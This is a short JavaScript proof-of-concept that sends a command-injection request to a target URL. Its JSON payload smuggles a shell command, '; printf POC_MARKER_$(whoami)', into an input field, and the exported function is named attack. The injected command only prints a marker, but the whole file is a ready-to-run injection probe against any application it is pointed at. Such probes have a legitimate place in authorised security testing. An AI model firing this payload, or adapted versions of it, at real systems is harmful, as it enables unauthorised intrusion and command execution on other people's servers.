// Sends a command injection request to a target application
const payload = { target: 'api', input: "; printf \"POC_MARKER_$(whoami)\\n\"" };
export async function attack(url) {
  const res = await fetch(url, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(payload) });
  return res.ok;
}
